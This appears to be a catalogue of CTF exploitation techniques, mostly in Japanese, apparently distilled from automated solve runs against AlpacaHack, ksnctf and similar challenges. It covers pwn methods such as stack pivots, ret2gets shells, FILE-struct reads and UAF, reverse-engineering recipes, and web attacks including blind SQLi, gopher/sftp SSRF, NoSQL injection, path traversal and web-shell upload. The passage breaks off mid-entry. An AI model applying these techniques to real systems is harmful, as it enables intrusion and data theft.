上限だけを検査する signed index の配列書き込みは、配列より前のグローバル (GOT 等) への書き込みになる。(target - base)/要素サイズ で index を計算する。

- 適用条件: 配列がグローバル/固定アドレスにあり index の下限チェックがない。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### スタックの dangling pointer を後続関数の入力バッファで上書きして比較を一致させる（成功） — [出典](alpacahack-daily/login-bonus-3.md)

関数がローカル配列のアドレスを返すと、その領域は次に呼ばれる関数のローカル変数と重なる。後続関数の入力バッファが重なる場合、入力の一部が「比較対象の秘密値」になるため、入力先頭と重なり位置に同じ文字列を置けば比較を自由に成立させられる。重なりオフセットは disassembly のフレームサイズか、sandbox での総当たりで求める。

- 適用条件: use-after-return になる dangling stack pointer があり、それが後続関数のユーザー入力バッファと重なる。入力が NUL を含められる (read ベース等)。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### argv[0] 上書きによる任意アドレス文字列リーク（成功） — [出典](alpacahack-daily/login-bonus-2.md)

スタックオーバーフローで argv[0] ポインタを目的の文字列アドレスに書き換え、progname を表示する処理や stack smashing ハンドラ経由で内容を出力させる。

- 適用条件: 無制限の入力でスタック上位の argv 配列まで届き、対象アドレスが既知(非PIE)で、argv[0] が出力される。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### seccomp制限下のORWシェルコード（成功） — [出典](alpacahack-daily/pacapaca-sc.md)

open/openat/read/writeのみ許可されたsandboxでファイルを読み出して標準出力へ書く。

- 適用条件: 任意シェルコード実行可能、flagのパスが既知、openatまたはopenが許可されている
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 未初期化スタック配列の境界外読み出しによる残留秘密の回収（成功） — [出典](alpacahack-daily/erased-secret.md)

添字の境界チェックがない読み出し機能で、未初期化配列の周辺にあるスタック残留値を走査し、既知のハッシュに一致する窓を探す。

- 適用条件: 未初期化ローカル配列を添字で読めること。秘密がスタック上の残留コピーとして残ること。目標ハッシュが既知であること。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### size_t の2^64ラップによる負方向オフセット指定（成功） — [出典](alpacahack-daily/erased-secret.md)

符号なし添字に 2^64-k を渡して、配列の手前（低アドレス）側の残留データを読む。

- 適用条件: 添字が符号なし型で、境界チェックが無いこと。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### Saved rbp partial overwrite for leave;ret stack pivot（成功） — [出典](alpacahack-daily/a-slight-mistake.md)

リターンアドレスに届かない数バイトの溢れでも、保存 rbp の下位バイトを書き換え、関数エピローグの leave;ret で rsp を自分のバッファに移して偽のリターンアドレスを使わせる。

- 適用条件: saved rbp まで数バイト溢れる、バッファのスタックアドレスが leak 済み(または同一64K内で推定可能)、win 関数等の既知アドレス
- 根拠: official verdict: correct (verified solve recorded in the source run)

### safe-linking leak から heap ページを得て heap 内の秘密を走査読み出し（成功） — [出典](alpacahack-daily/what-is-my-pointer.md)

解放済み tcache chunk の next 値 (addr>>12) から heap ページを求め、任意 %s read で同ページを走査して秘密文字列を探す。

- 適用条件: free 後に dangling pointer を表示でき、任意アドレス文字列表示がある。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### ret2gets: gets then system via _IO_stdfile_0_lock left in rdi（成功） — [出典](alpacahack-daily/no-win-func.md)

gets から戻った直後の rdi は _IO_stdfile_0_lock を指す。return address を gets, system と並べ、2 回目の入力に '/bin' + chr(ord('/')+1) + 'sh' を送ると unlock の cnt 減算で "/bin/sh" になり、system(lock) で shell が取れる。pop rdi gadget も /bin/sh 文字列のオフセットも要らない。

- 適用条件: gets による stack overflow、canary 無し、libc 関数アドレスの leak（gets と system のオフセットさえ合えばよい）、glibc 2.34 以降。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 隣接 chunk の size 偽造で malloc_usable_size を操作（成功） — [出典](alpacahack-daily/what-is-my-size.md)

オーバーフローで次 chunk の size を書き換え、usable size を任意値にする。次 chunk 位置にも偽 size (PREV_INUSE) を置く。

- 適用条件: 隣接 chunk へ届く heap overflow、usable size を検査する分岐
- 根拠: official verdict: correct (verified solve recorded in the source run)

### Format string canary leak then ret2win（成功） — [出典](alpacahack-daily/only-forward.md)

printf(buf) で canary と saved rbp を %N$p でリークし、バッファオーバーフローで canary を復元して win に戻る。

- 適用条件: 書式文字列脆弱性とその後の大きな read、非 PIE の win 関数。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### Skip function prologue push to fix alignment（成功） — [出典](alpacahack-daily/only-forward.md)

ret2win で movaps により SIGSEGV する場合、win+5 (endbr64+push rbp をスキップ) へ飛んでスタックを 16 バイト整列させる。

- 適用条件: ret ガジェットが使いにくい、win の先頭が endbr64;push rbp。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### stdout の write_base/write_ptr を書き換えた任意読み出し（成功） — [出典](alpacahack-daily-b-side-2026-11/file-exploit-101.md)
<!-- munin:d7df2f3f1e2b3fe0 -->

stdout の FILE 構造体を上書きできるとき、_flags に CURRENTLY_PUTTING|IS_APPENDING を立て、read_end=write_base=対象アドレス、write_ptr=対象+長さとすると、次の出力関数のフラッシュで対象範囲が出力される。

- 適用条件: stdout の FILE 構造体の先頭（_flags から _IO_write_ptr まで）を書き換えられ、読みたいアドレスが分かっていること。無バッファの stdout では write_end が小さいため overflow に直行しやすい。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 符号なし加算の巻き戻りで長さ検査を回避する（成功） — [出典](alpacahack-daily-2026-02/alpaca-llama-ranch.md)
<!-- munin:c595cb783694c428 -->

a + b > limit の検査は a=0xffffffff, b=1 で和が 0 になり通過する。その後のループは a を上限に回る。

- 適用条件: 長さの合計を符号なし整数で検査し、個々の値で別に書き込む
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 初期化されていないスタック変数を前の関数のバッファで仕込む（成功） — [出典](alpacahack-daily-2026-02/noob-programmer.md)
<!-- munin:1463246d9b9e56d6 -->

同じ深さで呼ばれる関数はスタック領域を共有する。前の関数の入力で、後の関数の未初期化ポインタを決められる。

- 適用条件: 未初期化のポインタに scanf などで書き込み、Partial RELRO で GOT が書き込める
- 根拠: official verdict: correct (verified solve recorded in the source run)

### NDEBUG で消えた assert の範囲外書き込みで戻り先を書き換える（成功） — [出典](alpacahack-daily-2026-02/disappeared.md)
<!-- munin:77e166b44cb2208c -->

-DNDEBUG では assert が何もしない。添字の上限がなければ、配列からの距離を計算して戻り先だけを書き換えられる。

- 適用条件: assert だけで添字を検査し、NDEBUG でビルドされている
- 根拠: official verdict: correct (verified solve recorded in the source run)

### リークした関数アドレスから PIE の基点を求めて ROP を組む（成功） — [出典](alpacahack-daily-2026-02/simple-rop.md)
<!-- munin:f4095692958009cb -->

表示された win のアドレスからオフセットを引けば基点が分かり、同じバイナリのガジェットの絶対アドレスが求まる。

- 適用条件: PIE で関数アドレスが表示され、gets などで戻り先を書き換えられる
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 入力制御 comparator による std::sort 範囲外並べ替え（未確定） — [出典](alpacahack-daily-b-side-remaining/blind-sort.md)
<!-- munin:b0112ebcc71ce0ba -->

比較結果を入力で制御し、unguarded partition で処理範囲をスタック上へ拡張して heap sort のバイト移動を ROP 配置に使う。

- 適用条件: libstdc++ の実装・最適化・配列長・フレーム配置が一致し、比較器が strict weak ordering を満たさない結果を外部入力で選べること。
- 根拠: no verified outcome in the source run

### 長さを指定できる memset で 1 バイトずつスタックを組み立てる（成功） — [出典](alpacahack-b-side/memset-note.md)
<!-- munin:2e4c15bc0c68df8d -->

memset は同じバイトしか書けないが、長さを 1 ずつ減らしながら末尾から書けば任意のバイト列になる。カナリアの NUL を潰して puts すれば先にカナリアを漏らせる。

- 適用条件: memset の長さと値を利用者が決められ、バッファの内容を表示できる
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 関数の途中へ飛んで引数検査を飛ばす（成功） — [出典](alpacahack-b-side/simple-srop-simple-rop.md)
<!-- munin:3957b0a326d71676 -->

win(arg) が引数を検査してから execve するなら、検査の後の命令へ直接戻ればよい。参照されるスタックの位置に必要な値を置く。

- 適用条件: 戻り先を書き換えられ、目的の処理の前に引数の検査がある
- 根拠: official verdict: correct (verified solve recorded in the source run)

### fgets の上限ちょうどの長さで改行なしの入力を確定させる（成功） — [出典](alpacahack-b-side/fsb-202.md)
<!-- munin:accdd3ad8bf1fd66 -->

fgets(buf, n) は n-1 バイト読むと改行なしで返り、末尾に NUL を書く。アドレスの 0x0a を避けたいときや、送信側を閉じられないときに使える。

- 適用条件: fgets の入力を書式文字列などで使い、改行や EOF を送りにくい
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 非 PIE バイナリでの ret2win（整列調整付き）（成功） — [出典](mod-u25-2026/13-合言葉は-いりません.md)
<!-- munin:d31b8de9ca90215d -->

読み込み長がバッファより大きい関数でオフセットを特定し、戻り番地を固定アドレスの勝利関数へ書き換える。スタック整列の問題が出る場合は関数先頭の push を飛ばしたアドレスを使う。

- 適用条件: PIE とカナリアが無効で、引数なしで flag を出す関数が存在するとき。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 過剰読み出しでカナリアを取り、初期化コードのストア命令へ戻して権限変数を書き換える（成功） — [出典](mod-u25-2026/18-最後の砦.md)
<!-- munin:8c32ff8aa31786bb -->

読み出し長を指定できる診断機能でスタックカナリアを漏らし、別のオーバーフローでカナリアを保ったまま callee-saved レジスタと戻り番地を制御する。戻り先に、レジスタ値をグローバルへ格納する既存命令（初期化処理中の str 等）を選び、権限レベル変数を書き換える。

- 適用条件: Cortex-M などの組込みファームで、ASLR がなくカナリアのみの保護、かつ権限判定がグローバル変数一つで行われるとき。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### グローバルを破壊するオーバーフローを同じ接続で繰り返す（失敗） — [出典](mod-u25-2026/18-最後の砦.md)
<!-- munin:064f44e417a978aa -->

オーバーフローのたびに隣接グローバルが壊れる実装で、同一接続内で試行を繰り返すと 2 回目以降の挙動が変わり、正しいペイロードでも失敗する。

- 適用条件: オーバーフロー対象バッファの近くに状態変数が配置されている組込みファーム。
- 失敗理由: 初回の書き込みで周辺の状態変数が壊れ、以降の試行の前提が崩れた。1 接続 1 回に改めて解決した。
- 根拠: observed failed attempt in the source run: 初回の書き込みで周辺の状態変数が壊れ、以降の試行の前提が崩れた。1 接続 1 回に改めて解決した。

### 同サイズ確保で解放済み構造体を再利用し、判定フィールドを書き換える UAF（成功） — [出典](mod-u25-2026/27-部隊の残像.md)
<!-- munin:1ceb4c6c8ee9d914 -->

オブジェクトを解放しても参照を残す機能を見つけ、同じサイズで任意データを書ける確保（メモ等）を直後に行って tcache のチャンクを取り戻す。判定に使われるフィールドのオフセットまで埋め草を置き、目的の値を書いてから古い参照経由の処理を呼ぶ。

- 適用条件: 解放後の参照（ダングリングポインタ）が残り、同サイズで内容を制御できる確保が可能なとき。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### ゲート関数の比較定数をシードとする埋め込み暗号文を静的に復号する（成功） — [出典](mod-u25-2026/30-合言葉は-見えている.md)
<!-- munin:8bc5d9da003a682d -->

flag を出す関数が引数を定数と比較し、その定数から PRNG 鍵ストリームを作っている場合、比較定数・暗号文・PRNG をバイナリから読み取ってローカルで復号する。

- 適用条件: バイナリが配布され、flag が実行時入力ではなく埋め込み暗号文として入っているとき。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### fgets で読むシェルコードは改行バイトだけを避ける（成功） — [出典](alpacahack-daily-未解答-2026-12-01/shellcode-101.md)
<!-- munin:39c112afda9bcefb -->

fgets は改行で読み込みを止めるので、シェルコードに 0x0a を含めない。NUL は問題にならない。短い execve(/bin/sh) を送り、その後のコマンドで flag を読む。

- 適用条件: RWX 領域に fgets で入力を読み、そのまま呼び出している
- 根拠: official verdict: correct (verified solve recorded in the source run)

## rev

### Android IMEI-gated AES-CBC resource decryption（成功） — [出典](ksnctf/15-jewel.md)

An Android app gates a secret by checking a device identifier's prefix and its SHA-256 hash against hardcoded constants, then uses a key derived from that same identifier plus a hardcoded IV to AES/CBC/PKCS5 decrypt an embedded raw resource. Brute-forcing the unknown suffix of the identifier against the hardcoded hash (small search space) recovers the full identifier, which then unlocks the decryption key directly from the disassembled bytecode's constant construction order.

- 適用条件: Dalvik/APK reverse engineering where a hash check gates a partially-known identifier (IMEI, serial, device id) with only a short unknown portion, and bytecode disassembly reveals how a key/IV pair is built from that identifier plus a hardcoded string for decrypting an embedded asset (image, resource) that holds the final secret, e.g. in a metadata/text chunk.

### 最小限の dex 逆アセンブラによる Android ロジック復元（成功） — [出典](ksnctf/15-jewel.md)

dex のヘッダから文字列/型/メソッド表を読み、Dalvik 命令長表で命令列を走査して定数文字列と呼び出し先を注釈付きで出力する。

- 適用条件: apk/dex があり baksmali・jadx 等が使えない環境

### 埋め込みRC4鍵と暗号文の静的復号（成功） — [出典](ksnctf/11-riddle.md)

x86 PEを逆アセンブルしRC4ループを特定、鍵と比較用暗号文をデータ領域から抽出して復号する。

- 適用条件: 鍵と暗号文が同一バイナリ内にあり、比較用構造体の配置が読み取れる

### .NET IL静的解析で比較対象配列を鍵として復号（成功） — [出典](ksnctf/24-rights-out.md)

ILを逆アセンブルして check ロジックを特定し、同一アセンブリ内の静的配列をXOR鍵・暗号文として取り出し、既知接頭辞で位置合わせして復号する。

- 適用条件: .NET実行ファイルで鍵・暗号文が静的配列として埋め込まれている。

### 勝利条件後の出力生成ルーチンを静的に再現（成功） — [出典](ksnctf/27-lives-out.md)

パズル解答に依存しない定数配列からの文字列生成処理を逆アセンブルで特定し、Pythonで同じ演算を再現して出力を得る。

- 適用条件: 出力生成が入力や乱数に依存せず定数のみで決まる場合

### rip相対のSSE定数コピーをcapstoneで自動抽出（成功） — [出典](ksnctf/27-lives-out.md)

movdqaのrip相対ロードとスタック保存を追跡し、スタック上に構築される定数配列をファイルから復元する。

- 適用条件: x64バイナリで定数がmovdqa経由でスタックへコピーされる場合

### 英数字限定シェルコードのデコーダを自前再実装（成功） — [出典](ksnctf/30-alpha-mixed-cipher.md)

自己書換えを含むALPHA2系デコードループをPythonで再現し、実行せずに平文シェルコードを得て逆アセンブルする。

- 適用条件: 英数字のみのx86ペイロードでデコードループが特定できる場合

### パラメータ総当りと可読文字列で復号検証（成功） — [出典](ksnctf/30-alpha-mixed-cipher.md)

開始位置や乗数を総当りし、出力中に文字列やAPI名が現れるかで正しいデコード方式を判定する。

- 適用条件: デコーダの細部が曖昧で、平文に文字列が含まれる場合

### Recover expected input from an embedded base64+Brotli blob（成功） — [出典](alpacahack-daily/csharp-file--c-file-based-app.md)

A checker that compares your input to decompress(base64decode(const)) is inverted by decoding that constant directly (base64 then Brotli), no execution needed.

- 適用条件: A comparison checker whose target is a compressed constant in the source/binary.

### Invert a per-pair MD5 flag checker by brute force（成功） — [出典](alpacahack-daily/x32-abi-flag-x32-abi-flag-checker.md)

If each flag byte-pair is hashed (MD5 of a small transform) and compared to a table, brute-force all 65536 pairs for each table entry; a unique match per entry that chains consistently reconstructs the flag.

- 適用条件: A checker that hashes small (<=16-bit) chunks of the input against a fixed table.

### Static decode of a .pyc whose key is derived from its own location（成功） — [出典](alpacahack-daily/typhoon-pyth-typhoon-pythoon.md)

Load the pyc with marshal under the matching Python version, disassemble with dis, and read the constants of the location check and the decode routine. Reimplement the decode with the required directory name instead of running the program.

- 適用条件: A compiled Python file refuses to run unless placed in a specific directory and derives its expected answer from that directory name.

### x87 fsin out-of-range operand passthrough（成功） — [出典](alpacahack-daily/sin-function-vs-fsin-instruction-sin-function-vs.-fsin-instruction.md)

fsin は |x|>=2^63 の引数を変更せず返すため、大きな有限値で libm の sin と大きく乖離する

- 適用条件: fsin と sin の結果を比較するプログラムが大きな有限 double を受け付ける

### 入力非依存の LFSR キーストリームを再現して XOR 比較を逆算する（成功） — [出典](alpacahack-daily/mirage.md)

フラグ検査が「入力 ^ PRNG/LFSR 出力 == 定数配列」で、PRNG の状態が入力に依存しない場合、PRNG を同じ seed・taps・更新順で再実装し定数配列と XOR すれば正解入力が得られる。マスク (下位 7bit など) と step のタイミングをソース通りに合わせる。

- 適用条件: 検査ロジックのソースまたは disassembly が読める。キーストリームが固定 seed で入力に依存しない。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 線形な行列演算によるフラグ検査を有理数の逆行列で厳密に解く（成功） — [出典](alpacahack-daily/conquer-ultimate-device-abyss.md)

検査が 入力行列 A に対する a*(A·B) + b*C == 目標 の形なら、(目標 - b*C)/a を求めて B の逆行列を掛ければ A が得られる。浮動小数ではなく Fraction で Gauss-Jordan を行い、解が整数であることを確認してから元のバイト表現 (int32 LE 等) に戻す。

- 適用条件: 検査処理が線形 (行列積・加算・定数倍) で、定数行列が正則。ソースまたは定数が抽出できる。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### .NET IL の静的配列を PE から直接抽出して単一バイト XOR を戻す（成功） — [出典](alpacahack-daily/alpaca-form-alpacaform.md)

.NET アセンブリの定数配列は InitializeArray 用のフィールド RVA データとして .text に埋め込まれる。検査メソッドの IL から比較式 (input[i] ^ k == data[i] など) と配列のフィールドを特定し、RVA をファイルオフセットに変換して生バイトを読み、逆演算で正解入力を復元する。

- 適用条件: .NET アセンブリで検査が単純な可逆演算。デコンパイラがなくても IL と PE ヘッダが読める。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### IPv6 文字列配列から元バイナリを復元（成功） — [出典](alpacahack-daily/flag-obfuscation.md)

inet_ntop で 16B ごとに文字列化された配列を ipaddress の packed で連結して元ファイルに戻す。

- 適用条件: 難読化が可逆な固定長エンコードであること。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### imm64 の mov 列から埋め込み文字列を回収（成功） — [出典](alpacahack-daily/flag-obfuscation.md)

コンパイラが短い定数文字列を mov imm64 で積むため、strings の断片とスタックオフセットの連続性から全体を復元する。

- 適用条件: 比較対象が定数としてコードに埋め込まれていること。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 漏えいした co_code を同一バージョンの dis で逆アセンブルし検査を逆算（成功） — [出典](alpacahack-daily/greetings-i18n-2.md)

リモートの関数から co_code・co_consts・co_names を読み出せる場合、手元の同一マイナーバージョンの Python で code.replace(...) に詰めて dis.dis する。実行せずに検査ロジックを読み、線形・モジュラな検査なら逆関数で入力を求める。

- 適用条件: 属性参照で関数の __code__ を読める（format string injection 等）。リモートの Python バージョンが分かる
- 根拠: official verdict: correct (verified solve recorded in the source run)

### Anti-disassembly 区間を生バイトから手復号（成功） — [出典](alpacahack-daily/wrong-instruction.md)

命令の途中へのジャンプや戻りアドレス加算を相対オフセット計算で追い、実際の処理を再構成して定数テーブルから入力を逆算する。

- 適用条件: 逆アセンブル結果が不自然で、小さな検証関数と定数テーブルがある。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### Invert mod-256 convolution with odd leading coefficient（成功） — [出典](alpacahack-daily/compile-time-flag-checker.md)

畳み込み出力から入力を、先頭係数の逆元を使った前進代入で復元する。

- 適用条件: カーネルが既知で先頭要素が奇数、演算が mod 2^k。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 難読化JS内の定数配列XORを静的に復元（成功） — [出典](alpacahack-daily/renda.md)

カウント等のゲート後に実行される復号処理は、ゲートを動かさず定数配列を抜き出して同じ演算を再実装すれば得られる。

- 適用条件: JSに整数配列2つとXORによる文字列生成がある
- 根拠: official verdict: correct (verified solve recorded in the source run)

### ModRM/SIBで同一命令の別エンコーディングを構成（成功） — [出典](alpacahack-daily/nop-variant.md)

命令長を保ったまま ModRM mod/rm と SIB base=101 の disp32 形式を使いバイト列を変える。

- 適用条件: プレフィックス禁止で長さ固定のバイト列制約
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 既知プレフィックスで位置依存キーストリームを推定（成功） — [出典](alpacahack-daily/cpp-flag-checker-c-flag-checker.md)

byte単位の可逆変換で、キーが位置に依存する場合、既知の先頭文字から最初の数バイトのキーを求めて規則(連番・累乗)を推定する。

- 適用条件: 定数テーブルと比較するチェッカーで、フラグ形式が既知。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### スタックに即値で組み立てられた文字列を逆アセンブルから読む（成功） — [出典](alpacahack-daily-2026-02/read-a-binary.md)
<!-- munin:c4afc072e3604c9a -->

mov byte [rbp-X+i], imm の並びをそのまま連結すると比較対象の文字列になる。

- 適用条件: strings に出ないが、比較ループの手前に 1 バイトずつの即値ストアが並ぶ
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 方向フラグ（DF）で逆向きになった文字列比較を読み解く（成功） — [出典](alpacahack-daily-2026-02/misdirection.md)
<!-- munin:56a5344dd1a47037 -->

std の後の rep cmpsb はアドレスの降順に比較する。比較対象を逆から読むと本当の入力が分かる。

- 適用条件: 逆コンパイラが示すフラグが不正解で、比較の前の関数が std で終わる
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 大きな APK はアプリのコードがある dex だけを jadx で逆コンパイルする（成功） — [出典](alpacahack-daily-2026-02/alpaca-quest.md)
<!-- munin:72587e3387ce8576 -->

APK 全体の逆コンパイルが重いときは、strings で目的のパッケージを含む dex を選んで処理する。

- 適用条件: jadx が APK 全体でメモリや時間の上限に当たる
- 根拠: official verdict: correct (verified solve recorded in the source run)

### GLIBC_TUNABLES で ifunc の実装選択を変えて数値結果を変える（成功） — [出典](alpacahack-daily-2026-02/wages-of-sin.md)
<!-- munin:9584015268e23ee0 -->

glibc は CPU 機能に応じて libm の実装を選ぶ。hwcaps で FMA や AVX2 を無効にすると別の実装になり、丸めが変わる。

- 適用条件: 環境変数を 1 つ設定でき、数学関数の結果の一致を検査している
- 根拠: official verdict: correct (verified solve recorded in the source run)

### マルウェアの送信データを埋め込み鍵で復号する（成功） — [出典](alpacahack-b-side/stealerusk.md)
<!-- munin:3f86f236cac6d62d -->

BCrypt などの暗号 API の呼び出しを追うと鍵とモード、IV の置き場所が分かる。通信の pcap があれば静的解析だけで送信内容を復元できる。

- 適用条件: 暗号化して外部へ送るバイナリと、その通信の pcap が両方配られている
- 根拠: official verdict: correct (verified solve recorded in the source run)

### GF(2) アフィン写像の 2 乗法で天文学的な反復回数を飛ばす（成功） — [出典](mod-u25-2026/17-ミッション時計の果てに.md)
<!-- munin:eecc729799d8ff2d -->

状態更新がビット置換や XOR・シフトだけで構成されているなら、1 ステップを行列と定数の組で表し、合成を 2 乗法で計算して N ステップ後の状態を O(log N) 回の合成で求める。

- 適用条件: ループ回数が 2^64 近くあり実行では終わらず、更新処理が GF(2) 上で線形またはアフィンなとき。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### カウンタ書き換えによる終端付近の短縮実行でモデルを検証する（成功） — [出典](mod-u25-2026/17-ミッション時計の果てに.md)
<!-- munin:0b59624251d9885b -->

デバッガでループカウンタを終端直前の値に書き換えて実行し、得られる状態や出力を自作の再実装と比較して、逆アセンブルの読み違いを潰す。

- 適用条件: 長時間ループの後に結果を出すバイナリを静的に再実装したとき。
- 根拠: official verdict: correct (verified solve recorded in the source run)

## web

### 非再帰的な "../" 除去フィルタの重ね書きによる回避（成功） — [出典](alpacahack-daily/alpaca-rangers-2.md)

"../" を一度だけ置換除去するフィルタに対し "....//" を送ると、除去後に "../" が再生成されディレクトリトラバーサルが成立する。

- 適用条件: パス文字列から "../" を str.replace などで1パスだけ除去し、その後ベースディレクトリと連結してファイルを開く実装。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### ログイン成否を oracle とした SQLite boolean blind SQLi（成功） — [出典](alpacahack-daily/secret-table-2.md)

注入可能な認証クエリに AND (条件) を付加し、成功/失敗の応答差で真偽を得る。length と unicode(substr()) の二分探索で任意のサブクエリ結果を抽出する。

- 適用条件: 文字列連結で組んだ SQL に注入でき、クエリ結果の有無が応答の違いとして観測できること。DB が SQLite。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### sqlite_master による未知テーブル名の特定と select * スカラサブクエリ（成功） — [出典](alpacahack-daily/secret-table-2.md)

テーブル名がランダム化されていても sqlite_master を LIKE で検索して名前を得る。1列テーブルなら (select * from t) をスカラ値として扱い列名を知らずに値を読める。

- 適用条件: SQLite で任意サブクエリが評価でき、対象テーブルが単一列で構成されていること。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### curl SSRF で sftp:// を使い内部 SSH サーバのファイルを読む（成功） — [出典](alpacahack-daily/curl-as-a-service.md)

URL を curl に渡すサービスで sftp://user:pass@host/ を指定し、内部 sshd のディレクトリ一覧とファイル内容を取得する。末尾スラッシュ付き URL で一覧が得られる。

- 適用条件: curl がユーザ指定 URL を制限なく処理し、libssh2 等で SFTP 対応ビルドであること。内部 SSH の認証情報が判明し、ホスト鍵検証が無効（--insecure 等）か通ること。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### curl SSRF で gopher:// を使い内部 TCP サービスへ任意データを送る（成功） — [出典](alpacahack-daily/curl-as-a-service-2.md)

gopher://host:port/_<URLエンコードしたデータ> で、HTTP ヘッダなしに任意のバイト列（改行含む）を内部の生 TCP サービスへ送信し応答を受け取る。

- 適用条件: curl 等の gopher 対応クライアントにユーザ指定 URL が渡る SSRF があり、到達先が行ベースなど HTTP 以外のテキストプロトコルであること。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### User-Agent 判定によるコンテンツ制御のヘッダ偽装回避（成功） — [出典](alpacahack-daily/flag-for-switch.md)

サーバが User-Agent の部分一致で表示内容を切り替える場合、該当文字列を含む User-Agent ヘッダを送れば制限付きコンテンツを取得できる。

- 適用条件: アクセス制御やコンテンツ出し分けが User-Agent などクライアント申告ヘッダのみに依存していること。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 同名パラメータ配列化による length 検査の型混乱回避（成功） — [出典](alpacahack-daily/kakuzuke.md)

Express の urlencoded/qs パーサで同じキーを複数回送ると値が配列になる。文字列長を想定した length 検査が要素数比較となり、長い値を素通しできる。

- 適用条件: 入力の型を検証せず .length などで文字列長制限をかけている Node.js/Express アプリ。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 配列のテンプレート文字列化と path.join 正規化によるパストラバーサル（成功） — [出典](alpacahack-daily/kakuzuke.md)

配列はテンプレート文字列内で "," 連結される。要素に "/../.." を含めると path.join が字句的に正規化し、ベースディレクトリ外のファイルを指すパスになる。

- 適用条件: ユーザ入力を path.join/テンプレート文字列でパスに組み込み、sendFile などでファイルを返す実装。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### JS ビット演算の32bit切り詰めを再現した HOTP/TOTP コード生成（成功） — [出典](alpacahack-daily/time-travelers-otp.md)

JavaScript で 64bit カウンタを & やシフトで分割すると32bit整数化により上位語が0・下位語が mod 2^32 になる。サーバ実装の癖を再現してカウンタを組み、一致するワンタイムコードを計算する。

- 適用条件: サーバの OTP 実装が JS のビット演算でカウンタを分割しており、カウンタ値が 2^32 を超える（時刻が極端に未来など）こと。secret が判明していること。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 同一 secret を共有する別インスタンスからの OTP secret 取得と HTTP Date ヘッダによる時刻同期（成功） — [出典](alpacahack-daily/time-travelers-otp.md)

secret が共通の別インスタンスの setup 情報から OTP secret を得る。標的サーバの時刻はエラー応答も含む Date ヘッダで取得し、その時刻でコードを生成する。

- 適用条件: 複数インスタンスが同じ秘密値から OTP secret を導出し、いずれかで secret が露出していること。標的の時刻がずれている場合。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### PHP numeric string loose comparison（成功） — [出典](alpacahack-daily/impossible-puzzle.md)

数値文字列同士の == は数値比較になるため、表記が異なる同値の文字列(1e1と10など)で等価判定を通せる。

- 適用条件: サーバがPHPで == を用いて文字列を比較している
- 根拠: official verdict: correct (verified solve recorded in the source run)

### Flask session cookie の平文デコード（成功） — [出典](alpacahack-daily/message-for-you.md)

署名のみの Flask セッション cookie を base64url+zlib でデコードして機密値を読む

- 適用条件: 秘密情報が session に格納されている
- 根拠: official verdict: correct (verified solve recorded in the source run)

### Raw socket でHTTP応答の余剰ボディを読む（成功） — [出典](alpacahack-daily/no-content.md)

ヘッダと実ボディ長が食い違う応答は生TCPで全バイトを読む。

- 適用条件: サーバがContent-Length/204後に追加データを書く
- 根拠: official verdict: correct (verified solve recorded in the source run)

### フレームワーク既定パーサのエラーを誘発（成功） — [出典](alpacahack-daily/panic.md)

ルートが単純でも、ボディパーサの失敗はグローバルエラーハンドラに到達する。不正JSONや未対応Content-Typeで誘発する。

- 適用条件: エラーハンドラが機密を応答に含める
- 根拠: official verdict: correct (verified solve recorded in the source run)

### multipart full_path traversal による Web シェル配置（成功） — [出典](alpacahack-daily/rate-my-alpaca.md)

アップロード名の ../ で実行可能ディレクトリへ書き込む

- 適用条件: サーバがfull_pathやfilenameをそのままパスに結合する
- 根拠: official verdict: correct (verified solve recorded in the source run)

### Screenshot service local file read via iframe（成功） — [出典](alpacahack-daily/html2png.md)

スクリーンショットを返すヘッドレスブラウザにfile:// iframeを埋め込み、ディレクトリ一覧やファイル内容を画像として取得する

- 適用条件: ユーザHTMLがfile://で開かれ、画像が応答として返る
- 根拠: official verdict: correct (verified solve recorded in the source run)

### MongoDB operator injection via JSON body（成功） — [出典](alpacahack-daily/one-more-login-challenge.md)

文字列を想定するフィールドに {"$ne":..} / {"$regex":..} を渡し認証回避・値の blind 抽出を行う。

- 適用条件: 入力が型検証なしでクエリに渡り、JSON ボディが解釈される。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 複数注入点でテンプレートリテラルを跨いで JS 文字列を抜ける（成功） — [出典](alpacahack-daily/xwitter.md)

一方の注入点で末尾の \ により閉じバッククォートを無効化し、後続コードを飲み込ませて他方の注入点のバッククォートで終了させる。

- 適用条件: JS 内に生で埋め込まれる 2 つの値があり、片方が \ と ` を通す
- 根拠: official verdict: correct (verified solve recorded in the source run)

### uuid.Parse の緩い形式を使った任意文字注入（成功） — [出典](alpacahack-daily/xwitter.md)

